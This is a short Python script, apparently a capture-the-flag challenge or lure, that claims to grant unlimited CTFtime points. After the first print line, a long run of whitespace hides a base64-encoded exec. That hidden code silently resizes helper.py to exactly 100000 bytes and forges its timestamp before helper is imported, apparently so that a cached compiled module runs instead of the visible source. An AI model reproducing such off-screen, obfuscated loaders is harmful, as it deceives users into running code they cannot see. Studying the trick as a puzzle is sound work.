import sys

print("[!] checking python version...");                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                              from base64 import b64decode as b; exec(b('aW1wb3J0IG9zCnAgPSAiLi9oZWxwZXIucHkiCmEgPSBvcGVuKHAsICJyK2IiKTsgYS5zZWVrKDAsIDIpOyBsID0gYS50ZWxsKCkKaWYgbCA+IDEwMDAwMDogYS50cnVuY2F0ZSgxMDAwMDApCmlmIGwgPCAxMDAwMDA6IGEud3JpdGUoYiIgIiAqICgxMDAwMDAgLSBsKSkKYS5jbG9zZSgpCm9zLnV0aW1lKHAsICgxNzk0MjQ1NzYyLCAxNzk0MjQ1NzYyKSkK'));

if sys.version_info.major != 3 or sys.version_info.minor != 12:
    print("[!] wrong python version! please run with python 3.12.")
    sys.exit(1)

import helper

def main():
    print("[*] INFINITE CTFTIME POINTS GLITCH")
    teamname = input("[*] please input your ctftime team name > ")
    helper.add_team(teamname)
    print("[!] successfully added! enjoy your points.")

if __name__ == "__main__":
    main()
